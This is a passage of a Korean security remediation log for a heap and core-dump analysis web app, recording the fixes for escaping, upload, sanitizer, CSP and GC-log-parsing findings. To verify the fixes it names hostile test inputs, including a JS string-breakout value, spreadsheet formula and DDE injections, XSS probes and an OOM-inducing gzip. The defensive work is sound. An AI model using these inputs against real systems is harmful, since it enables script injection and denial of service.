| [정보] MAT 원문 같은 출처·sandbox 없음, 정제기 `javascript:` 허용 | 같은 결론. 에이전트는 MAT 실행을 못 해 추정, 이쪽은 조작 덤프로 MAT 를 돌려 이스케이프를 실측 | S3-013 |
| [정보] AI 채팅 assistant 메시지 위조 | 자기 세션에만 저장된다(`canAccess`). 출력 가림(`maskText`)도 거치고 렌더러가 안전하다 | 반영 안 함 |
| [정보] 누수 권장 조치 `th:utext` | 같은 결론 | S3-016 |
| [정보] CSP 없음 | 맞다 — 이미 H13(S6)이다 | 5절 표 |
| 양호 판정(SQL·코드 삽입·XML·LDAP·리다이렉트·응답 분할·형식 문자열·DNS·zip slip·스레드 덤프 gz·MAT 쿼리 인자·파일명 경로 변수·HTTP SSRF·업로드 저장 위치·화면별 이스케이프) | 같은 결론 | 4절 |

## 7. 조치 (2026-12-18, 사용자 지시 "S3-003, 004, 005, 006, 008, 010, 014 조치 진행하세요.")

| ID | 바꾼 것 | 파일 | 검증 |
|---|---|---|---|
| S3-003 | 데이터 섬 JSON 의 `<`·`>`·`&` 를 JSON 유니코드 이스케이프(`\u003c`·`\u003e`·`\u0026`)로 바꾸는 공용 헬퍼 하나로 두 섬을 묶었다. 세 글자는 JSON 구조 문자가 아니라 문자열 값 안에서만 나오므로 `JSON.parse` 결과는 같다 | `util/JsonDataIsland`(신규) · `HeapDumpViewController.toDataIsland` · `GcLogViewController` | `JsonDataIslandTest` 2(왕복 동일·꺾쇠 없음) · `UiRefreshWiringTest`·`GcLogTemplateSmokeTest` 갱신 — 실제 템플릿 렌더에서 `<!--<script>` 원문 줄이 섬 안에 `<` 없이 실리고 뒤 `gc-log-analyze.js` 가 살아 있다 |
| S3-004 | 소스 보기에 ⑥ **허용 루트** 검사를 더했다. `coredump.source.allowed-roots`(application.properties, @Value 전용, 기본 `/usr/src,/usr/include,/usr/local/src,/usr/local/include`) 아래의 **실제 경로**만 연다. 루트도 실제 경로로 풀어 비교하고(링크 루트), 상대·없는 루트는 무시한다. 금지 디렉토리(④)가 먼저다. 거부는 `action=source-denied reason=outside-allowed-root` | `HeapDumpConfig`(`getCoreDumpSourceAllowedRoots`) · `CoreDumpAnalyzerService.isUnderAllowedRoot` · `application.properties` | `CoreDumpSourceViewGuardTest` +5 — `#line` 으로 정한 루트 밖 `.c` 거부, 루트 안 링크가 밖을 가리키면 거부, 빈 루트면 전부 거부, `/…/srcx` 경계, 설정 파싱. 이 서버의 코어 결과 3건에는 소스 위치가 있는 프레임이 없어(읽기 전용 확인) 기능 손실이 없다. 빌드 소스를 이 서버에 두는 경우 운영자가 루트를 더한다 |
| S3-005 | `GET`·`DELETE /api/llm/insight/{filename}` 도 `heapInsightKey`(FilenameValidator + 합성 키 거부)를 거친다. 거부는 400 | `HeapAiApiController` | `AiInsightKeyGuardTest` +2 — 합성 키 6종 조회·삭제 400 + 저장소 호출 없음, 힙 파일명은 그대로 조회·삭제 |
| S3-006 | 인라인 `onclick` 의 JS 문자열에 넣던 값을 `data-*`(escHtml)로 옮기고 `this.dataset` 으로 읽는다. `analyze.js` 는 긴 인라인 코드를 `gotoLeakSuspectByTitle`·`gotoTopConsumerDetail` 함수로 뺐다 | `analyze.js` · `leak-rules.html` · `gc-log-index.js` | `InlineHandlerStringGuardTest` 2(검사 정규식이 고치기 전 6곳을 잡고 지금은 0곳 — git HEAD 대조로 확인, 정규식 자체 검증). 헤드리스 Chrome 에서 실제 `common.js` 로 고치기 전·후를 클릭: 전에는 `O'Reilly` 가 문법 오류로 버튼을 죽이고 `x');window.pwned++;//` 가 실행됐다 → 후에는 4종 이름이 원문 그대로 넘어가고 오류·실행 없음. 따옴표가 든 Suspect 제목 이동·악성 클래스명 전달도 확인 |
| S3-008 | 'MAT 인덱스 정리'를 MAT 산출물 이름(`{base}.index`·`{base}.threads`·`{base}.{a2s·domIn·domOut·i2sv2·idx·inbound·o2c·o2hprof·o2ret·outbound}.index`)으로 좁혔다. `deleteHistory` 의 `deleteHeapDump=true` 가 다른 덤프를 지우던 길도 함께 닫힌다(그 덤프와 `.gz` 는 1단계에서 따로 지운다) | `FileManagementService.isMatArtifactOf` · `deleteFile` · `HeapDumpAnalyzerService.deleteHistory` | `HeapDeleteMatArtifactTest` 3 — 실제 `deleteFile("app.hprof")` 뒤 `app.prod.hprof`·`app.20261215.hprof.gz`·`app.exec`·`apple.hprof`·`app.prod.index` 등이 남는다. 종류 목록은 운영 `data/` 의 MAT 산출물 17세트 실측과 같다 |
| S3-010 | 파일명 제어문자(`\p{Cntrl}`·U+0085·U+2028·U+2029)를 공용 `FilenameValidator.hasControlChars` 로 판정해 `validate`·`validateSafe`(힙 조회·GC·스레드 덤프)·힙 업로드·코어 검증(코어·실행 파일·번들 대상)에서 거부한다. sysroot 번들 안 파일명은 주석대로 지운다(종전엔 NUL 만). 검증 전에 원문 이름을 찍던 업로드 로그 10줄은 `AuthUtil.logSafe` 로 감쌌다 | `FilenameValidator` · `FileManagementService.uploadFile` · `CoreDumpAnalyzerService.validateCoreDumpFilename` · `CoreDumpSysrootService.safeUploadName` · `HeapFileApiController` · `HeapDumpViewController` · `CoreDumpApiController` · `ThreadDumpApiController` | `UploadFilenameControlCharTest` 5 — 9종 제어문자 이름 거부(확장자 토글 ON 포함, 파일 미생성), 정상·한글·선행 `-`·NBSP 이름 통과, 코어·sysroot, 업로드 컨트롤러 로그에 맨몸 이름 인자가 없는지 소스 검사 |
| S3-014 | 엑셀 수식 중화(`= + - @` 탭·CR 앞 `'`)를 `CsvCodec.neutralizeFormula` 한 곳으로 모으고 `spreadsheetCell`(중화 + RFC 4180, 숫자는 그대로)을 만들었다. 전송 이력 CSV 와 LLM Guard 이력이 같은 규칙을 쓴다. **RAG 학습 CSV 는 중화하지 않는다** — 색인기가 읽고 가져오기와 바이트 왕복하는 기계용 파일이다 | `util/CsvCodec` · `ServerController.csvCell` · `LlmGuardAdminController.safeCell` | `CsvCodecTest` +1 · `CsvExportFormulaGuardTest` 2 — `=HYPERLINK(…)`·DDE(`=cmd…`) 중화, 음수 숫자 그대로, `cell` 은 중화하지 않음 |

- 전체 `mvn test` **1657건 통과**(라이브 4건 skip, 새 22건).
- **12-18 14:38 운영 반영**(사용자 지시 "2.7.15로 두고 재기동 및 전체 푸시, 커밋 진행하세요." — 재빌드 + `restart.sh`, 기동 17.1초, ERROR 없음). `application.properties` 는 `.gitignore` 대상이라 `coredump.source.allowed-roots` 줄은 저장소에 실리지 않는다 — 코드 기본값(`HeapDumpConfig.DEFAULT_CORE_SOURCE_ROOTS`)이 같다. 커밋 aaae055.
- 남은 S3 미조치(7절 시점): S3-002(중) · S3-007 · S3-009 · S3-011 · S3-012 · S3-013 · S3-015, 정보 S3-016~019. → 8절에서 S3-007·009·013 조치.

## 8. 3차 조치 (2026-12-18, 사용자 지시 "S3-007, S3-009, S3-013, S4-006 개선 진행하세요.")

S4-006 은 `S4_PROCESS_REMOTE.md` 8절.

| ID | 바꾼 것 | 파일 | 검증 |
|---|---|---|---|
| S3-007 | LLM 연결 시험 결과의 provider·model·error·예외 문구를 `Common.escHtml` 로 감싸고 지연 시간은 `Number()` 로만 넣는다. 최근 탐지 심각도는 허용 목록(`critical·high·medium·low`, `.dds-*` 클래스와 같음)이 아니면 `medium`. 업로드 대기열 상태 문구(서버가 되돌린 파일명이 든 오류 메시지)를 이스케이프한다 | `llm-settings.html` · `history.html` · `upload-queue.js`(캐시 키 `?v=2026-12-18`) | `EscapeGapGuardTest` 3 |
| S3-009 ① 덮어쓰기 | 코어·실행 파일 업로드를 `tmp/upload-*.part` 로 받은 뒤 **같은 이름이 없을 때만** dumpfiles/ 로 옮긴다(`Files.move` 에 `REPLACE_EXISTING` 없음 — 동시 업로드 경합도 409). 같은 이름의 코어는 **409**(종전엔 WARN 로그만 남기고 덮어씀). 실행 파일은 `planExecPlacement` 로 정한다 — 없으면 새로 둔다 · **이 코어에만 연결된 실행 파일이면 내용 교체**(화면이 "새 업로드는 이름이 같아도 변경"으로 보내는 경로) · 같은 내용이면 기존 파일 재사용(같은 프로그램의 코어 여러 개) · 그 밖(남의 코어, 다른 코어가 쓰는 다른 내용)은 **409**. 실행 파일이 거부되면 코어도 저장하지 않는다. 실행 파일 이름 검사가 `try` 안에 있어 잘못된 이름이 500 으로 나가던 것도 400 으로 바로잡았다 | `CoreDumpApiController.upload`·`attachExec` · `CoreDumpAnalyzerService`(`newUploadTemp`·`moveIntoDumpFiles`·`planExecPlacement`·`applyExecPlacement`) | `CoreDumpUploadOverwriteGuardTest` 8 |
| S3-009 ② 남의 코어 연결 | 서버에 있는 파일을 실행 파일로 고르는 경로(`execFilename`)와 Files 화면 페어링(`POST /api/files/{f}/pair`)이 **코어 자신(400)·다른 코어 덤프(409)** 를 거부한다(`checkExecTarget`). 코어 판정은 목록(`listExistingDumpFiles`)과 같은 기준 — `.exec` 도 아니고 어느 코어의 실행 파일로도 등록되지 않은 파일 | `CoreDumpAnalyzerService.isCoreDumpEntry`·`checkExecTarget` · `HeapFileApiController.pairCoreExec` | 같은 테스트(`attachExistingCoreRejected`) |
| S3-009 ③ 번들 선점 | `POST /api/core-dump/{f}/libs` 는 그 코어 파일이 있을 때만 받는다(없으면 404, 번들 디렉토리를 만들지 않음) | `CoreDumpApiController.uploadLibBundle` | 같은 테스트(`libsForMissingCoreRejected`) |
| S3-009 ④ staging | 번들 해제 임시 디렉토리를 `sysroots/{코어}.staging` 에서 `tmp/sysroot-staging-*`(무작위)로 옮겼다. 원격 수집의 교체는 `rename` 이 안 되면(다른 파일시스템) 파일 단위로 옮긴다 | `CoreDumpSysrootService.newStagingDir`·`collectFromOrigin`·`ingestUploads` | `CoreDumpSysrootUploadTest.stagingDoesNotCollideWithOtherCoreBundle` + 기존 정리 단언 갱신 |
| S3-013 ① 정제기 | `allowUrlProtocols` 에서 `javascript` 를 뺐고, http(s) 가 아닌 링크(상대경로·`#`·남은 스킴)는 `javascript:void(0)` 대신 **href 를 지운다**(글자색은 `.mat-frame a` 가 준다). 정제 결과에 `javascript:` URL 이 남지 않는다 | `util/HtmlSanitizer` | `MatHtmlDefenseTest` 3(대소문자·앞 공백·엔티티·작은따옴표 표기, http 링크 유지, 스크립트·이벤트 속성 제거 회귀) |
| S3-013 ② MAT 원문 CSP | `/report/{f}/mat-page/**` 응답에 `Content-Security-Policy` — `script-src 'self' 'unsafe-hashes'` + MAT 인라인 핸들러 두 해시, `object-src 'none'`·`base-uri 'none'`·`form-action 'none'`·`frame-ancestors 'self'`. MAT 산출물 전수(60 ZIP·1,363쪽)의 인라인 스크립트는 `onload="preparepage();"` 와 `onclick="hide(this, 'expN'); return false;"` 뿐이라, 후자를 `data-mat-exp="expN" onclick="hide(this, this.dataset.matExp); return false;"` 고정 문자열로 바꿔 해시 하나로 묶었다. `mat://` 링크는 `javascript:void(0)` 대신 href 를 떼고 `data-mat-link` 를 남긴다(상위 화면의 클래스명 링크 활성화가 이것을 찾고 `href="#"` 를 다시 준다 — 키보드 포커스 유지). **iframe `sandbox` 는 쓰지 않았다** — 불투명 출처가 되면 상위 화면이 iframe 문서에 들어가지 못해 클래스명 링크가 죽고, SameSite 세션 쿠키가 안 실려 MAT 의 `code.js`·이미지도 못 받는다 | `HeapReportApiController`(`MAT_PAGE_CSP`·`normalizeMatInlineHandlers`·`suppressMatProtocolLinks`) · `analyze.js`(`activateClassLinksInIframe`, 캐시 키 `?v=2026-12-18`) | `MatHtmlDefenseTest` 3 + **헤드리스 Chrome 실측**(아래) |
| S3-013 ③ 스택 모달 폴백 | 프레임 파싱이 0건일 때 MAT 원문을 `innerHTML` 로 넣던 것을 `DOMParser` 로 글자만 꺼내 `<pre>` 의 `textContent` 로 넣는다(`_matHtmlToText`) | `analyze.js` | `MatHtmlDefenseTest.analyzeJsFallbackIsText` |

- **헤드리스 Chrome 실측(S3-013 ②)** — 실제 MAT ZIP(`heapdump_gmadomain_2_Leak_Suspects.zip`)을 앱의 실제 변환 메서드(target/classes, 리플렉션)로 풀고, 실제 CSP 문자열을 헤더로 내려 주는 소형 서버 + `analyze.js` 에서 꺼낸 실제 `activateClassLinksInIframe` 로 확인했다. CSP 적용: 본문 onload 실행(`#header[role=navigation]`), 펼치기 클릭 `block→none`, CSS·이미지 정상, 클래스명 링크 17개 활성화·클릭 시 상위 `showComponentDetail` 호출, **정상 MAT 페이지에서 CSP 위반 0건**. 이스케이프 실패를 흉내 내 심은 `<img onerror>`·`<script>`·`javascript:` 링크 3종은 **모두 차단**(위반 3건). 대조군(CSP 없음)에서는 3종 모두 실행됐다.
- **수정 전 코드 대조** — 새 테스트를 수정 전 커밋(HEAD) 작업 트리에 넣어 돌렸다: 15건 실패(옛 정제기 출력 `javascript:alert%281%29`, 같은 이름 코어·남의 코어 실행 파일 업로드 200, 없는 코어 번들 통과, staging 충돌로 다른 코어 번들 삭제, 네 곳 이스케이프 누락 등). 수정 후 전부 통과.
- 전체 `mvn test` **1691건 통과**(라이브 4건 skip, 새 26건 — S4-006 7건 포함). **v2.7.16 으로 12-18 18:01 운영 반영.**
- 남은 S3 미조치: S3-002(중) · S3-011 · S3-012 · S3-015, 정보 S3-016~019.
- 남은 확인: `'unsafe-hashes'` 를 모르는 오래된 브라우저(Firefox 105 미만·Safari 15.4 미만)에서는 MAT 원문 탭의 펼치기·트리 그리기만 멈춘다(내용은 보인다). 이 서버 코어 결과 중 같은 내용의 실행 파일을 공유하는 코어가 있으면, 한쪽 코어를 지울 때 실행 파일이 함께 지워지는 기존 동작(`deleteDump`)은 그대로다(S1-006 과 함께 볼 것).

## 9. 4차 조치 (2026-12-19, 사용자 지시 "S3-015은 내부망에 해당하기에 건너뜁니다. S3-002, S2-006 개선 진행 하세요.")

S2-006 은 `S2_AUTHN_AUTHZ.md` 10절. S3-015 는 **수용**(3절 상태).

| ID | 바꾼 것 | 파일 | 검증 |
|---|---|---|---|
| S3-002 ① 줄 리더 | 새 `parser/gclog/BoundedLineReader` — 줄마다 앞 `gclog.max-line-chars`(4096) 글자만 남기고 나머지는 줄 끝까지 **읽으면서 버린다**. 줄 끝(`\n`·`\r`·`\r\n`)·마지막 줄 처리는 `BufferedReader.readLine` 과 같게 맞췄다(스레드 덤프 `LineReader` 와 달리 제어문자를 지우지 않는다 — GC 파싱 결과가 바뀌지 않게). 선택 인자 `maxTotalChars` 에 닿으면 EOF 로 끝내고 `limitHit()` 로 알린다 | `BoundedLineReader`(신규) | `BoundedLineReaderTest` 6(BufferedReader 와 17가지 입력 대조, 32KB 버퍼 경계의 CRLF, 개행 없는 5천만 글자, 끝없는 입력) |
| S3-002 ② 여섯 곳 | 업로드 판별 `sniffFormat` · 머리 읽기 `headLines`(Peek·묶기 후보) · gz 끝 시각 `lastTimestampStreaming` 은 줄 상한 + 읽는 양 상한(판별·머리 4M 글자 `SNIFF_MAX_CHARS`, 끝 시각은 분석 상한). 분석 본체 `GcLogEngine.analyze` 는 줄 상한 + 1(긴 줄을 한 글자 더 남겨 기존 절단·`truncatedLines` 집계가 그대로 돈다, 바이트 상한은 종전대로 `CountingInputStream`). 조각 형식 판별 `sniffMember`(이어 붙이기)는 줄 상한 + 읽는 양 상한 — 종전엔 상한이 아예 없었다 | `GcLogAnalyzerService` · `GcLogEngine` | `GcLogNoNewlineGuardTest` 5(개행 없는 gz 의 판별·머리·끝 시각, 정상 gz 회귀, GC 코드에 `new BufferedReader`·`readAllLines`·`readAllBytes`·`.lines()` 가 다시 들어오면 실패) · `BoundedLineReaderTest` 엔진 2 |
| S3-002 ③ 업로드 정리 | 등록까지 끝나지 않으면 `finally` 가 파일을 지운다. 종전엔 `catch (IOException)` 만 있어 OOM 같은 `Error`·런타임 예외 뒤에 파일이 DB 등록 없이 남았고 같은 이름 재업로드가 409 로 막혔다 | `GcLogApiController.upload` | `GcLogUploadCleanupTest` 4(판별 중 Error·등록 중 예외·형식 아님 → 파일 없음, 정상 → 남김) |

- **실측(같은 공격 입력, 같은 하네스)** — 개행 없는 6억 글자를 gzip 한 **583,194바이트** 파일을 `-Xmx64m` JVM 에서 실제 클래스로 돌렸다(스크래치, 운영 미접촉).
  - 수정 전(HEAD `952f996` 을 임시 worktree 에서 컴파일): `sniffFormat` 에서 **`OutOfMemoryError: Java heap space`**(`GcLogAnalyzerService.java:1357`).
  - 수정 후: `sniffFormat` = UNKNOWN **84ms**, `peek` = UNKNOWN 33ms, `GcLogEngine.analyze` = `NOT_GC_LOG` 2.6초(바이트 상한 2GB 안에서 6억 글자를 끝까지 풀어 보고 형식 아님으로 끝남). 세 경로 모두 OOM 없음.
- 그 밖에 남은 읽기: LLM·RAG 응답, gdb·MAT 출력의 `readLine` 은 업로드 내용이 아니라 S7(자원 고갈)에서 본다. 힙 덤프 gz 해제 상한(S3-011)도 S7.
- 전체 `mvn test` 1724건 통과(S2-006 포함, 라이브 4건 skip). **12-19 20:57 운영 반영**(2.7.16 유지, 기동 16.6초, ERROR 없음 — `S2_AUTHN_AUTHZ.md` 10절).
- 남은 S3 미조치: S3-011 · S3-012, 정보 S3-016~019. 수용: S3-015.

